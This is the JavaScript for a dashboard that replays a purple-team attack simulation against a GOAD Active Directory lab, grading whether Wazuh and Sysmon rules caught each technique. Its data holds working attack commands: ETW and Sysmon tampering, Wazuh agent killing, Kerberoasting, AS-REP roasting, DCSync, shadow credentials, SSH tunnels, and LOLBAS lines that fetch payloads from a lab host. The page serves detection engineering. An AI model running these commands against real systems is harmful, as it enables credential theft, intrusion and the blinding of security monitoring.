/* GOAD Attack Simulation Replay
   Renders the campaign timeline. Each technique may carry TWO verdicts:
     v      — the original campaign reading
     vFix   — the repository-verified verdict after re-testing
   Where both exist and differ, the row shows the correction inline rather
   than silently replacing the original: the page doubles as a corrections log.
   No inline script, no eval, no innerHTML from remote data. */
(function () {
  'use strict';

  /* ── phase metadata ─────────────────────────────────── */
  var PHASES = {
    1: { name: 'Phase 1 · ETW bypass testing', cls: 'p1' },
    2: { name: 'Phase 2 · Active Directory batteries', cls: 'p2' },
    3: { name: 'Phase 3 · LOLBAS / masquerade', cls: 'p3' },
    4: { name: 'Phase 4 · Sensor removal ladder', cls: 'p4' }
  };

  var CAUSES = {
    'Config Gap':     'c-config',
    'Rule Gap':       'c-rule',
    'Platform Limit': 'c-platform',
    'Structural Gap': 'c-structural',
    'Prevention':     'c-prevention',
    '—':              ''
  };

  /* ── the campaign ───────────────────────────────────── */
  var DATA = [
    /* ─────────── PHASE 1 — ETW ─────────── */
    { id: '1A', phase: 1, name: 'EtwEventWrite NOP patch (0xC3)',
      attck: 'T1562.006', v: 'missed', cause: 'Platform Limit',
      cmd: 'VirtualProtect(EtwEventWrite, 1, PAGE_EXECUTE_READWRITE)\nmemcpy(EtwEventWrite, "\\xC3", 1)',
      did: 'Nothing. The patched child process recorded MORE events than the control — user-mode ETW patching does not blind the kernel driver.',
      why: 'Sysmon collects through its kernel minifilter and ETW-TI, not the user-mode provider path the patch corrupts.',
      fix: 'No rule can close this. Detection would require ETW-TI consumer content inspection, which this estate does not run.' },

    { id: '1B', phase: 1, name: 'Autologger Start=0 (registry)',
      attck: 'T1562.006', v: 'missed', cause: 'Config Gap', reTested: true,
      vFix: 'detected', ruleFix: '100408 lvl 13',
      cmd: 'reg add HKLM\\SYSTEM\\CurrentControlSet\\Control\\WMI\\Autologger\\EventLog-Sysmon /v Start /t REG_DWORD /d 0',
      did: 'Original reading: no alert. Re-test with 100216 and 100408 present: the command line matches 100216 at level 14 and the registry value set matches 100408 at level 13.',
      why: 'The original run predates the EID 13 registry rules. The event was generated the whole time and nothing keyed on it.',
      fix: 'Already fixed by 100216 (fltmc/sc stop command line) and 100408 (EID 13 + Autologger path + DWORD detail).' },

    { id: '1C', phase: 1, name: 'ScriptBlockLogging suppression',
      attck: 'T1562.006', v: 'missed', cause: 'Rule Gap',
      cmd: 'reg add HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\ScriptBlockLogging /v EnableScriptBlockLogging /t REG_DWORD /d 0',
      did: 'Nothing fired. The write lands in Sysmon EID 13, which ships, but no rule matches this key path.',
      why: 'No rule keys on the ScriptBlockLogging policy path. Detection is a rule-space problem, not a telemetry one.',
      fix: 'Add an EID 13 rule on targetObject ~ ScriptBlockLogging with details 0x00000000, level 13.' },

    { id: '1D', phase: 1, name: 'logman stop "SYSMON TRACE"',
      attck: 'T1562.006', v: 'missed', cause: 'Rule Gap', reTested: true,
      vFix: 'detected', ruleFix: '100404 lvl 12',
      cmd: 'logman stop "SYSMON TRACE" -ets',
      did: 'Cosmetic only — Sysmon kept writing. Command line did not match any rule at the time. 100404 now keys EID 1 command lines containing logman.',
      why: 'The stop is harmless to collection, but the attempt is a tamper signal in its own right and is now graded.',
      fix: 'Covered by 100404. Consider adding -ets specifically to a higher level if the noise floor allows.' },

    { id: '1E', phase: 1, name: 'Disable Sysmon channel (wevtutil sl)',
      attck: 'T1562.002', v: 'missed', cause: 'Structural Gap',
      cmd: 'wevtutil sl Microsoft-Windows-Sysmon/Operational /e:false',
      did: 'Channel disabled. 100405 exists but keys on EID 1, which cannot be written once the channel is off — the change destroys its own evidence.',
      why: '0 of 62 EID 1 events in the window were the wevtutil call itself. The sensor goes quiet before it can report the cause.',
      fix: 'No in-band rule can close this. Needs an external sensor or the manager-side absence monitor (B-spec): alert when a channel that normally emits goes to zero.' },

    { id: '1F', phase: 1, name: 'sc stop Sysmon64',
      attck: 'T1562.001', v: 'na', cause: 'Prevention', reTested: true,
      vFix: 'detected', ruleFix: '100214 lvl 12 (re-parented)',
      cmd: 'sc stop Sysmon64',
      did: 'DENIED at local admin and at SYSTEM — Sysmon self-protects. The attempt itself is graded once 100214 is reachable.',
      why: '100214 had an unsatisfiable <if_group> where it sat, so it could never fire. A placement bug, not a logic bug.',
      fix: 'Re-parent 100214 so its parent group resolves; then the denied stop is a level 12 signal.' },

    { id: '1G', phase: 1, name: 'Surface D — kernel / DKOM',
      attck: 'T1014', v: 'na', cause: 'Platform Limit',
      cmd: '— not attempted',
      did: 'Out of scope. Requires a kernel primitive the campaign did not develop.',
      why: 'Recorded so it is not later mistaken for an untested detection gap.',
      fix: 'N/A.' },

    /* ─────────── PHASE 2 — AD ─────────── */
    { id: '2A', phase: 2, name: 'Kerberos user enumeration',
      attck: 'T1087.002', v: 'detected', cause: '—', rule: '100340', level: 13,
      cmd: 'impacket-GetNPUsers sevenkingdoms.local/ -usersfile users.txt -dc-ip 192.168.56.10',
      did: '100340 fired: repeated AS-REQ for principals that do not exist.',
      why: 'Volume of failed AS-REQ against unresolvable principals is a reliable enumeration signal.',
      fix: 'Working as intended.' },

    { id: '2B', phase: 2, name: 'RID cycling (lookupsid)',
      attck: 'T1087.002', v: 'detected', cause: '—', rule: '100374', level: 13,
      cmd: 'lookupsid.py sevenkingdoms.local/vagrant:****@192.168.56.10 0-5000',
      did: '100374 fired on the 4625 burst the RID sweep generates.',
      why: 'Brute-guessing RIDs produces many failed auths in a short window.',
      fix: 'Working as intended.' },

    { id: '2C', phase: 2, name: 'Password spray',
      attck: 'T1110.003', v: 'detected', cause: '—', rule: '100374', level: 13,
      cmd: 'crackmapexec smb 192.168.56.10 -u users.txt -p **** --pass-pol',
      did: '100374 fired once the spray crossed 10 failures/hour.',
      why: 'One password across many accounts stays under per-account lockout; only the sustained pattern is caught.',
      fix: 'Working as intended. A careful one-guess-per-account spray stays below the gate by design.' },

    { id: '2D', phase: 2, name: 'AS-REP roasting',
      attck: 'T1558.004', v: 'missed', cause: 'Structural Gap', reTested: true,
      vFix: 'detected', ruleFix: '100370 lvl 5', levelFix: 5,
      cmd: 'impacket-GetNPUsers north.sevenkingdoms.local/eddard.stark:**** -dc-ip 192.168.56.11 -request',
      did: 'Original reading: zero alerts, recorded as a structural gap. Re-test: 4771 fires and 100370 grades it — the rule had been shadowed.',
      why: '4776/4771 were being consumed by level-0 rules 100160/100161 before they reached the custom tree. Re-parenting exposed them. The "no telemetry" conclusion was wrong.',
      fix: 'Already fixed by the re-parent. Consider raising 100370 above level 5 for AS-REP specifically — it is currently the lowest actionable grade in the Kerberos set.' },

    { id: '2E', phase: 2, name: 'Kerberoasting',
      attck: 'T1558.003', v: 'missed', cause: 'Structural Gap', reTested: true,
      vFix: 'detected', ruleFix: '100104 lvl 10', levelFix: 10,
      cmd: 'impacket-GetUserSPNs sevenkingdoms.local/vagrant:**** -dc-ip 192.168.56.10 -request',
      did: 'Original reading: zero alerts, "TGS-REQ not monitored". Re-test: 100104 had been catching it all along — 4769 for any service account not in the machine$/krbtgt allowlist.',
      why: 'The draft never queried which rule consumed its 4769 events. 100344 was keyed on SPN format while the field carries the account name, so that rule could never match; 100104 was doing the work.',
      fix: 'Already covered. Add child 100510 lvl 12 for 4769 with etype 0x17 (RC4) to distinguish high-value crackable tickets from routine AES.' },

    { id: '2F', phase: 2, name: 'DCSync (DRSUAPI)',
      attck: 'T1003.006', v: 'detected', cause: '—', rule: '100102', level: 14,
      cmd: 'secretsdump.py -just-dc sevenkingdoms.local/Administrator:****@192.168.56.10',
      did: '100102 fired on 4662 carrying the replication GUIDs, with subjectUserName negated against machine accounts.',
      why: 'Replication rights are unusual outside DC-to-DC traffic; the negation keeps routine machine replication quiet.',
      fix: 'Working as intended. Known blind spot: DCSync from a $-suffixed principal is negated away by design.' },

    { id: '2G', phase: 2, name: 'Shadow credentials',
      attck: 'T1556', v: 'detected', cause: '—', rule: '100260', level: 16,
      cmd: 'certipy shadow add -username vagrant@sevenkingdoms.local -password **** -account "KINGSLANDING$"',
      did: '100260 fired: 5136 with attributeLDAPDisplayName msDS-KeyCredentialLink and operationType Value Added.',
      why: 'Key credentials on an account are PKINIT-usable and survive password resets — a high-confidence tamper signal.',
      fix: 'Working as intended.' },

    { id: '2H', phase: 2, name: 'WMI event subscription persistence',
      attck: 'T1546.003', v: 'missed', cause: 'Rule Gap', reTested: true,
      vFix: 'partial', ruleFix: '100192/100193 lvl 11',
      cmd: 'Register-WmiEvent -Query "SELECT * FROM __InstanceCreationEvent …" -Action { … }',
      did: 'EID 19/20/21 all ship. The original table said no rule covers them; 100192/100193 do grade the scheduled-task and process-creation side of the chain, but the WMI triad itself is still only partially covered.',
      why: 'Perfect telemetry, incomplete rule coverage. The gap is narrower than "zero rules" but real for the filter/consumer EIDs.',
      fix: 'Add explicit EID 19 (filter), 20 (consumer) and 21 (binding) rules — the volume is low, so a level 12 rule on any of the three is affordable.' },

    { id: '2I', phase: 2, name: 'Clear Security log',
      attck: 'T1070.001', v: 'partial', cause: 'Rule Gap', reTested: true,
      vFix: 'detected', ruleFix: '100142 lvl 16 · 100219 lvl 15',
      cmd: 'wevtutil cl Security',
      did: 'Originally caught only at level 5 via stock 63103 — below the dashboard display floor, so effectively invisible. 1102 now routes through 100142 at level 16 after re-parenting to 63103.',
      why: 'The event existed; it was graded too low to surface. A severity defect, not a coverage defect.',
      fix: 'Already fixed. Bypass still open: clearing the Application log walks past 100219, which filters channel=System, and erases its own 104 record.' },

    { id: '2J', phase: 2, name: 'Reverse SSH tunnels (5 concurrent, SOCKS)',
      attck: 'T1572', v: 'missed', cause: 'Structural Gap',
      cmd: 'ssh -R 2389:127.0.0.1:389 -D 1080 vagrant@192.168.56.3',
      did: '67 Sysmon EID 3 events to port 22, zero rules. LDAP arriving through the tunnel is attributed to [::1] by the DC, so 1644 cannot name the origin.',
      why: 'The source IP is laundered to loopback before the DC ever writes the event. No amount of rule logic recovers an address that was never recorded.',
      fix: 'Rule 100513 — outbound EID 3 to port 22 is the pre-tunnel tell. Detect the establishment, not the tunnelled traffic.' },

    { id: '2K', phase: 2, name: 'BloodHound through the tunnel',
      attck: 'T1069.002', v: 'partial', cause: 'Rule Gap', rule: '100354', level: 13,
      cmd: 'bloodhound-python -d sevenkingdoms.local -u vagrant -p **** -c All -ns 192.168.56.10',
      did: '100354 fired on directory-read volume — rate-based, not technique-based. It cannot distinguish enumeration from a legitimate bulk read.',
      why: 'The rule measures how much, not what. Volume gates catch sustained enumeration and miss low-and-slow entirely.',
      fix: 'Pair the volume rule with 100350 (unsigned bind) so a Linux-origin enumeration has two independent signals.' },

    /* ─────────── PHASE 3 — LOLBAS ─────────── */
    { id: '3A', phase: 3, name: '20 vendor masquerades (Teams, OneDrive, Zoom…)',
      attck: 'T1036.005', v: 'partial', cause: 'Rule Gap', rule: '92052', level: 4,
      cmd: 'Copy-Item C:\\Windows\\System32\\cmd.exe "$env:LOCALAPPDATA\\Microsoft\\Teams\\current\\Teams.exe" -Force',
      did: 'Caught, but by coincidence: generic process-creation at level 4, not by any originalFileName vs image comparison.',
      why: 'The event carries both image and originalFileName. Nothing correlates them, so the masquerade itself is invisible.',
      fix: 'Wazuh XML cannot compare two fields — this needs a manager-side post-processor: alert when image ends with originalFileName but is not under System32.' },

    { id: '3B', phase: 3, name: 'mshta execution', attck: 'T1218.005',
      v: 'partial', cause: 'Rule Gap', rule: '92052', level: 4,
      cmd: 'mshta http://192.168.56.3/payload.hta', did: 'Generic process-creation only, level 4.', why: 'No LOLBAS-specific rule for mshta.', fix: 'Dedicated level 10 rule on image ~ mshta.exe.' },
    { id: '3C', phase: 3, name: 'rundll32', attck: 'T1218.011',
      v: 'partial', cause: 'Rule Gap', rule: '92052', level: 4,
      cmd: 'rundll32.exe javascript:"\\..\\mshtml,RunHTMLApplication"', did: 'Generic only.', why: 'No rule for rundll32 with a javascript: or url.dll argument.', fix: 'Level 10 on rundll32 with javascript: / scrobj.dll in the command line.' },
    { id: '3D', phase: 3, name: 'certutil -decode', attck: 'T1140',
      v: 'partial', cause: 'Rule Gap', rule: '92052', level: 4,
      cmd: 'certutil -decode payload.b64 payload.exe', did: 'Generic only.', why: 'No certutil decode rule.', fix: 'Level 10 on certutil with -decode / -urlcache.' },
    { id: '3E', phase: 3, name: 'bitsadmin /transfer', attck: 'T1197',
      v: 'partial', cause: 'Rule Gap', rule: '92052', level: 4,
      cmd: 'bitsadmin /transfer j http://192.168.56.3/p.exe C:\\p.exe', did: 'Generic only.', why: 'No BITS rule.', fix: 'Level 10 on bitsadmin /transfer.' },
    { id: '3F', phase: 3, name: 'forfiles /c', attck: 'T1218',
      v: 'partial', cause: 'Rule Gap', rule: '92052', level: 4,
      cmd: 'forfiles /p C:\\ /m *.txt /c "cmd /c calc.exe"', did: 'Generic only.', why: 'No rule for forfiles spawning a child.', fix: 'Level 10 on forfiles with /c and a child process.' },
    { id: '3G', phase: 3, name: 'pcalua -a', attck: 'T1218',
      v: 'partial', cause: 'Rule Gap', rule: '92052', level: 4,
      cmd: 'pcalua.exe -a C:\\Windows\\System32\\calc.exe', did: 'Generic only.', why: 'No pcalua rule.', fix: 'Level 10 on pcalua -a.' },

    { id: '3H', phase: 3, name: 'regsvr32', attck: 'T1218.010', v: 'na', cause: 'Prevention',
      cmd: 'regsvr32 /s /n /u /i:http://192.168.56.3/x.sct scrobj.dll',
      did: 'Did not execute — blocked by WDAC / AppLocker policy.', why: 'Prevention is not detection. Recorded so it is not miscounted as a coverage win.', fix: 'N/A — the control held.' },
    { id: '3I', phase: 3, name: 'installutil', attck: 'T1218.004', v: 'na', cause: 'Prevention',
      cmd: 'installutil.exe /logfile= /LogToConsole=false /U C:\\evil.dll',
      did: 'Did not execute — blocked.', why: 'Prevention only.', fix: 'N/A.' },

    { id: '3J', phase: 3, name: 'AMSI bypass battery', attck: 'T1562.001', v: 'na', cause: 'Prevention',
      cmd: 'Invoke-… (7-script battery)',
      did: 'Quarantined before execution. No telemetry was generated because nothing ran.', why: 'Prevention only — the single prevention event in the campaign.', fix: 'N/A. Note that a quarantined script produces no EID 1, so "no alert" here is correct.' },

    /* ─────────── PHASE 4 — SENSOR REMOVAL ─────────── */
    { id: '4A', phase: 4, name: 'taskkill /F Sysmon64', attck: 'T1562.001', v: 'na', cause: 'Prevention',
      cmd: 'taskkill /F /IM Sysmon64.exe', did: 'DENIED even at SYSTEM.', why: 'Sysmon self-protection.', fix: 'N/A.' },
    { id: '4B', phase: 4, name: 'sc stop Sysmon64', attck: 'T1562.001', v: 'na', cause: 'Prevention',
      cmd: 'sc stop Sysmon64', did: 'DENIED, error 5.', why: 'Service protected.', fix: 'N/A.' },

    { id: '4C', phase: 4, name: 'fltmc unload SysmonDrv', attck: 'T1562.001', v: 'partial', cause: 'Structural Gap', reTested: true,
      vFix: 'detected', ruleFix: '100216 lvl 14',
      cmd: 'fltmc unload SysmonDrv',
      did: 'The unload SUCCEEDS at SYSTEM: EID 1/7/10/13 fall to zero, only EID 3 survives. The act itself is now graded — 100216 fires at level 14 on the command line. What stays unmeasured is the blindness that follows.',
      why: 'Dual outcome. Detection covers the command; nothing covers the consequence. The original report called this a pure gap, which was half wrong.',
      fix: 'Keep 100216. Add the consequence rule: process telemetry at zero while network events continue → level 14. That is the manager-side differential in the B-spec.' },

    { id: '4D', phase: 4, name: 'sc config Sysmon64 start=disabled', attck: 'T1562.001', v: 'missed', cause: 'Rule Gap', reTested: true,
      vFix: 'detected', ruleFix: '100216 lvl 14',
      cmd: 'sc config Sysmon64 start= disabled', did: 'SUCCEEDS, reboot-persistent. Command line matches 100216 once the rule is reachable.', why: 'Same sc.exe tamper family as 1F.', fix: 'Covered by 100216.' },

    { id: '4E', phase: 4, name: 'Autologger Start=0 at SYSTEM', attck: 'T1562.006', v: 'missed', cause: 'Config Gap', reTested: true,
      vFix: 'detected', ruleFix: '100408 lvl 13 (conditional)',
      cmd: 'reg add HKLM\\SYSTEM\\…\\WMI\\Autologger\\EventLog-Sysmon /v Start /t REG_DWORD /d 0',
      did: 'SUCCEEDS at SYSTEM (denied at local admin). 100408 fires while Sysmon is still alive to see the EID 13. After 4C unloads the driver there is no EID 13 left, so the combination is silent.',
      why: 'The rule is real but conditional on ordering: unload first, then tamper, and it cannot fire.',
      fix: 'Sequence-aware detection is not expressible in a single rule. The absence monitor covers the combined case.' },

    { id: '4F', phase: 4, name: 'Kill the Wazuh agent', attck: 'T1562.001', v: 'missed', cause: 'Structural Gap',
      cmd: 'taskkill /F /IM wazuh-agent.exe\nsc config WazuhSvc start= disabled',
      did: '73 minutes of total silence. Delivery dropped to zero documents. Rule 504 did not fire.',
      why: '504 keys the string "Agent disconnected", which a killed process never sends. The manager only observes absence, and nothing measures absence.',
      fix: 'No rule can close this. The only control is per-agent-per-channel volume on the manager (B-spec): alert when a channel that normally emits goes silent.' }
  ];

  /* ── state ──────────────────────────────────────────── */
  var S = { verdict: 'all', phase: 0, q: '' };

  var $ = function (id) { return document.getElementById(id); };

  /* ── helpers ────────────────────────────────────────── */
  function esc(s) {
    return String(s == null ? '' : s)
      .replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;')
      .replace(/"/g, '&quot;');
  }

  var VLABEL = { detected: 'DETECTED', partial: 'PARTIAL', missed: 'MISSED', na: 'N/A' };
  var VCLS   = { detected: 't-det', partial: 't-par', missed: 't-mis', na: 't-na' };

  function tag(v) {
    return '<span class="tag ' + (VCLS[v] || 't-na') + '">' + (VLABEL[v] || 'N/A') + '</span>';
  }

  /* effective verdict = corrected one when present */
  function effective(t) { return t.vFix || t.v; }

  function matches(t) {
    if (S.phase && t.phase !== S.phase) return false;
    if (S.verdict !== 'all') {
      var e = effective(t);
      if (S.verdict === 'detected' && e !== 'detected') return false;
      if (S.verdict === 'partial'  && e !== 'partial')  return false;
      if (S.verdict === 'missed'   && e !== 'missed')   return false;
      if (S.verdict === 'na'       && e !== 'na')       return false;
    }
    if (S.q) {
      var hay = [t.id, t.name, t.attck, t.rule, t.ruleFix, t.cause, t.cmd, t.did]
        .join(' ').toLowerCase();
      if (hay.indexOf(S.q) === -1) return false;
    }
    return true;
  }

  /* ── metrics ────────────────────────────────────────── */
  function renderTiles() {
    var n = DATA.length, c = { detected: 0, partial: 0, missed: 0, na: 0 };
    DATA.forEach(function (t) { c[effective(t)] = (c[effective(t)] || 0) + 1; });
    var rate = n ? Math.round(((c.detected + c.partial * 0.5) / n) * 100) : 0;
    var conflicts = DATA.filter(function (t) { return t.vFix && t.vFix !== t.v; }).length;

    $('tiles').innerHTML =
      tile(n, 'Techniques', 'across 4 phases', 'var(--ink)') +
      tile(c.detected, 'Detected', 'rule fired, verified', 'var(--det)') +
      tile(c.partial, 'Partial', 'fired but under-graded', 'var(--par)') +
      tile(c.missed, 'Missed', 'telemetry, no rule', 'var(--mis)') +
      tile(rate + '%', 'Detection rate', 'partial = half credit', 'var(--ink)');

    if (conflicts) {
      $('conflictNote').hidden = false;
      $('cfCount').textContent = conflicts;
    }
  }

  function tile(n, label, sub, colour) {
    return '<div class="tile"><div class="tn" style="color:' + colour + '">' + n +
      '</div><div class="tl">' + label + '</div><div class="tsub">' + sub + '</div></div>';
  }

  /* ── timeline ───────────────────────────────────────── */
  function stepHTML(t) {
    var cls = 'step ' + effective(t) + ' clickable';
    var v = effective(t);
    var showBoth = t.vFix && t.vFix !== t.v;

    var verdicts = showBoth
      ? '<div class="vg"><span class="vlab">original</span>' + tag(t.v) + '</div>' +
        '<span class="arrowmark">→</span>' +
        '<div class="vg"><span class="vlab">verified</span>' + tag(t.vFix) + '</div>'
      : '<div class="vg">' + tag(v) + '</div>';

    var ruleTxt = showBoth
      ? (t.ruleFix || '—')
      : (t.rule || (t.ruleFix || '—'));

    return '<div class="' + cls + '" data-id="' + esc(t.id) + '" tabindex="0" role="button">' +
      '<div class="rid">' + esc(t.id) + '</div>' +
      '<div>' +
        '<div class="sname">' + esc(t.name) + '</div>' +
        '<div class="smeta">' +
          '<span class="chip">' + esc(t.attck) + '</span>' +
          '<span class="chip rule">' + esc(ruleTxt) + '</span>' +
          '<span class="cause ' + (CAUSES[t.cause] || '') + '">' + esc(t.cause) + '</span>' +
        '</div>' +
      '</div>' +
      '<div class="verdicts">' + verdicts + '</div>' +
    '</div>';
  }

  function renderTimeline() {
    var host = $('timeline');
    var out = '', any = false;

    [1, 2, 3, 4].forEach(function (p) {
      var rows = DATA.filter(function (t) { return t.phase === p && matches(t); });
      if (!rows.length) return;
      any = true;
      out += '<section class="phase ' + PHASES[p].cls + '">' +
        '<h2 class="phase-h"><span class="pdot"></span>' + esc(PHASES[p].name) +
        ' <span class="pcount">' + rows.length + ' technique' + (rows.length === 1 ? '' : 's') +
        '</span></h2>' + rows.map(stepHTML).join('') + '</section>';
    });

    host.innerHTML = any ? out : '<div class="empty">No technique matches these filters.</div>';

    if (any) {
      var steps = host.querySelectorAll('.step');
      Array.prototype.forEach.call(steps, function (el, i) {
        setTimeout(function () { el.classList.add('in'); }, Math.min(i * 60, 900));
      });
    }
  }

  function replay() {
    var host = $('timeline');
    var steps = host.querySelectorAll('.step');
    Array.prototype.forEach.call(steps, function (el) { el.classList.remove('in'); });
    Array.prototype.forEach.call(steps, function (el, i) {
      setTimeout(function () { el.classList.add('in'); }, i * 60);
    });
  }

  /* ── drawer ─────────────────────────────────────────── */
  function openDetail(id) {
    var t = null;
    DATA.forEach(function (x) { if (x.id === id) t = x; });
    if (!t) return;

    var showBoth = t.vFix && t.vFix !== t.v;
    $('dwKicker').textContent = 'Phase ' + t.phase + ' · ' + t.attck;
    $('dwTitle').textContent = t.id + ' — ' + t.name;

    var h = '';

    h += '<div class="dlab">Command</div><div class="dcmd">' + esc(t.cmd) + '</div>';

    h += '<div class="dlab">What the sensor recorded</div>' +
         '<div class="dbody-t">' + esc(t.did) + '</div>';

    h += '<div class="dlab">Verdict</div>';
    if (showBoth) {
      h += '<div class="drow">' +
        '<div class="dbox no"><div class="dh">Original reading</div><p>' + esc(VLABEL[t.v]) +
          (t.rule ? ' · ' + esc(t.rule) : '') + '</p></div>' +
        '<div class="dbox yes"><div class="dh">Verified after re-test</div><p>' +
          esc(VLABEL[t.vFix]) + (t.ruleFix ? ' · ' + esc(t.ruleFix) : '') + '</p></div>' +
      '</div>';
    } else {
      var k = effective(t) === 'detected' ? 'yes'
            : effective(t) === 'missed'   ? 'no' : 'mid';
      h += '<div class="dbox ' + k + '"><div class="dh">' + esc(VLABEL[effective(t)]) +
           '</div><p>' + esc(t.rule || t.ruleFix || 'no rule') +
           (t.level ? ' · level ' + t.level : '') + '</p></div>';
    }

    h += '<div class="dlab">Root cause — ' + esc(t.cause) + '</div>' +
         '<div class="dbody-t">' + esc(t.why) + '</div>';

    h += '<div class="dlab">What would fix it</div>' +
         '<div class="dbody-t">' + esc(t.fix) + '</div>';

    $('dwBody').innerHTML = h;
    $('scrim').classList.add('on');
    $('drawer').classList.add('on');
    $('drawer').setAttribute('aria-hidden', 'false');
  }

  function closeDetail() {
    $('scrim').classList.remove('on');
    $('drawer').classList.remove('on');
    $('drawer').setAttribute('aria-hidden', 'true');
  }

  /* ── wiring ─────────────────────────────────────────── */
  function wire() {
    var fbar = $('filters');
    fbar.addEventListener('click', function (e) {
      var b = e.target.closest('.fbtn');
      if (!b) return;
      if (b.hasAttribute('data-p')) {
        S.phase = Number(b.getAttribute('data-p'));
        Array.prototype.forEach.call(
          fbar.querySelectorAll('[data-p]'),
          function (x) { x.classList.toggle('on', x === b); });
      } else if (b.hasAttribute('data-f')) {
        S.verdict = b.getAttribute('data-f');
        Array.prototype.forEach.call(
          fbar.querySelectorAll('[data-f]'),
          function (x) { x.classList.toggle('on', x === b); });
      }
      renderTimeline();
    });

    $('search').addEventListener('input', function (e) {
      S.q = e.target.value.trim().toLowerCase();
      renderTimeline();
    });

    $('timeline').addEventListener('click', function (e) {
      var s = e.target.closest('.step');
      if (s) openDetail(s.getAttribute('data-id'));
    });
    $('timeline').addEventListener('keydown', function (e) {
      if (e.key !== 'Enter' && e.key !== ' ') return;
      var s = e.target.closest('.step');
      if (s) { e.preventDefault(); openDetail(s.getAttribute('data-id')); }
    });

    $('dwClose').addEventListener('click', closeDetail);
    $('scrim').addEventListener('click', closeDetail);
    document.addEventListener('keydown', function (e) {
      if (e.key === 'Escape') closeDetail();
    });

    $('replayBtn').addEventListener('click', replay);
    $('resetBtn').addEventListener('click', function () {
      S.verdict = 'all'; S.phase = 0; S.q = '';
      $('search').value = '';
      Array.prototype.forEach.call(
        $('filters').querySelectorAll('.fbtn'),
        function (x) { x.classList.toggle('on', x.getAttribute('data-f') === 'all' || x.getAttribute('data-p') === '0'); });
      renderTimeline();
    });
  }

  function init() {
    renderTiles();
    renderTimeline();
    wire();
  }

  if (document.readyState === 'loading') {
    document.addEventListener('DOMContentLoaded', init);
  } else {
    init();
  }
})();
